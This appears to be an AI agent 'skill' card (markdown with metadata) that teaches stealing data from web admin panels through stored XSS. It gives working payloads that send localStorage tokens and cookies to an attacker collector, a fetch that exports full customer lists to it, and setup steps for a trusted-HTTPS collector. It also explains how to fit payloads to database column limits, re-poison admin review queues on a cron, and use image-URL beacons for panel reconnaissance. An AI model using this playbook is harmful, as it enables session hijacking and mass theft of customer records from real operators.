---
name: admin-browser-exfil
aliases: ["浏览器里把数据带出来", "后台页面数据往外传", "浏览器导出被拦怎么绕"]
description: "Use when exfil from an admin browser must work."
version: 1.0.0
license: MIT
author: hermes-curator
metadata:
  hermes:
    tags: [xss, exfil, admin-panel, beacon, localStorage, https-collector]
    category: security
---

# Admin-browser exfil engineering

Stored XSS and image beacons only pay off if three things are solved before deployment: the exfil endpoint is reachable from the target's network/region, the payload matches how the panel stores its token, and the payload fits the sink column. Get any one wrong and the payload deploys "successfully" and can never fire.

Use together with the hunting skills (`xss-session-harvest`, `admin-panel-xss-exfil`) — this card is the substrate they assume.

## 脚本清单

本卡的可执行件在 `scripts/`，直接调，不用自己拼：

- `scripts/collector.py`（2562B）— HTTPS XSS collector: logs every hit to xss_hits.log
  `python3 scripts/collector.py` ｜ 环境变量 XSS_LOG/XSS_PORT/XSS_SPILL

占位符 `<host>` / `<token>` 按现场替换；带 `-h` 的先跑一遍看全参。

## 1. Pin the auth storage before writing the payload

- Many Vue/React admin panels (RuoYi plus-ui and forks) keep the token in `localStorage` (`Admin-Token`, `token`, `access_token`) and send `Authorization: Bearer <t>`. `fetch(url,{credentials:'include'})` carries **cookies only** → 401 even for a logged-in admin.
- Confirm the key by loading the panel's JS or login page and reading `Object.keys(localStorage)`; then read the token in the payload:
  `t=localStorage['Admin-Token']||localStorage['token']||''`
- Send both channels when unsure: `{credentials:'include',headers:{Authorization:'Bearer '+t}}`. An API that reflects `Origin` plus `Access-Control-Allow-Credentials: true` accepts the header even cross-origin (verify with an `OPTIONS` preflight: `Allow-Headers` must include `authorization`).
- `credentials:'include'` alone against a localStorage-token panel is the #1 silent failure: the record looks planted, the request 401s forever.

## 2. Self-host the collector on a trusted HTTPS origin

Foreign webhook services can be unreachable from the operator's region (CN especially). Do not make the operation depend on them.

1. Point a `sslip.io` / `nip.io` name at your public IP: `<ip>.sslip.io` resolves to the IP with no registration.
2. Issue a real cert: `certbot certonly --webroot -w <webroot> -d <ip>.sslip.io` (a self-signed cert makes `fetch` fail silently and `sendBeacon` to http:// is blocked as mixed content).
3. nginx `listen 443 ssl` → `proxy_pass http://127.0.0.1:8899`; keep `client_max_body_size` large (a customer export can be MBs).
4. Collector logs method, path, UA, Referer, Origin, Cookie and body; spill bodies >100KB to separate files; answer image-ish paths with a 1×1 GIF.

`scripts/collector.py` is the working collector; `references/payload-cookbook.md` has the nginx block and payload set.

## 3. Budget the payload to the sink column

- Profile/KYC admin-editable columns are commonly `varchar(255)`. Bisect once (200 → 245 → 300 → 400): 245 passes, 300 returns a generic 请求失败. Keep every payload ≤245 characters.
- Compress: relative API paths, drop defaults (`pageNum=1`), single-letter vars, omit `mode:'no-cors'` (a simple POST still reaches the server even when the CORS check hides the response).

## 4. Cover every render context in one batch

| Context | Shape |
|---|---|
| Plain text cell (name/title/remark) | `<img src=x onerror="...">` |
| Attribute value (image URL, avatar) | `x" onerror="..."` — survives templates that concatenate the URL into `<img src="...">` |
| Token leak without fetch | `location='https://collector/?t='+encodeURIComponent(localStorage['Admin-Token'])` |
| Cookie-only panel | `location='https://collector/?c='+encodeURIComponent(document.cookie)` |
| Full-list pull | `fetch('/api/admin/customer/export',{...token...}).then(r=>r.text()).then(d=>fetch(collector,{method:'POST',body:d}))` |

Deploy several variants across fields and record types; you cannot know which one the panel escapes.

## 5. Image-field beacon = panel recon without XSS

Any user-supplied image URL that the reviewer's page renders is a beacon: point `frontCard`/`backCard` (or an avatar) at the collector. When the reviewer opens the queue the browser loads it, and the collector captures **Referer (= the real panel URL)**, IP and UA — even when the sink escapes HTML, because the request happens regardless.

Serve the 1×1 GIF so the reviewer sees no broken icon. Treat the hit as recon only; the Referer reveals the panel origin, not data.

## 6. Keep the queue poisoned and the watch armed

- Admin review queues sort newest-first: a payload submitted once scrolls off. Re-submit a fresh record on a cron (every ~30 min) cycling payload variants.
- Run the collector check (new hits → loot dir) on a 1-minute cron; a separate watcher polls the platform for gate/line changes.
- Until a real hit lands, the report says "armed, awaiting trigger". Never write the takeover as obtained.

## Pitfalls

- Payload without the localStorage header against a localStorage panel → permanent 401; verify with a self-request carrying a stolen/own token before claiming deployment.
- Payload over the column limit → generic 请求失败 on write; bisect the length first.
- Self-signed HTTPS / raw IP endpoint → browser blocks the fetch; trusted cert + hostname only.
- A beacon hit is not a compromise: it proves the reviewer opened the page.
- If the admin login answers a uniform "no permission" across UA, Origin/Referer, X-Forwarded-For, Host, tenant/client headers and a valid captcha, treat it as IP-whitelisted and stop password guessing — browser-side beacons are the remaining path.
